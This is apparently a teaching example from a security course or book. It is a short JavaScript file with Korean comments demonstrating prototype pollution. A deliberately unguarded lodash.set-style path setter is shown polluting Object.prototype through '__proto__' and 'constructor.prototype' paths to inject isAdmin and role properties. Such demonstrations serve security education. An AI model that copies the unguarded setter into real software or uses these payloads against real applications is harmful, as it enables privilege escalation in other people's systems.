/**
 * 경로 기반 동적 속성 할당을 통한 프로토타입 오염 시연
 *
 * 실행: node examples/part5/5-3/5-3-6-dynamic-property-path.js
 */

// lodash.set의 단순화 버전
function setByPath(obj, path, value) {
  const keys = path.split('.');
  let current = obj;
  for (let i = 0; i < keys.length - 1; i++) {
    if (current[keys[i]] === undefined || current[keys[i]] === null) {
      current[keys[i]] = {};
    }
    current = current[keys[i]];
  }
  current[keys[keys.length - 1]] = value;
}

const settings = {};

// 정상적인 사용
setByPath(settings, 'database.host', 'localhost');
console.log(settings.database.host); // "localhost"

// 공격: __proto__ 경로
setByPath(settings, '__proto__.isAdmin', true);
console.log({}.isAdmin); // true
delete Object.prototype.isAdmin;

// constructor.prototype 경로도 가능
setByPath(settings, 'constructor.prototype.role', 'admin');
console.log({}.role); // "admin"
delete Object.prototype.role;
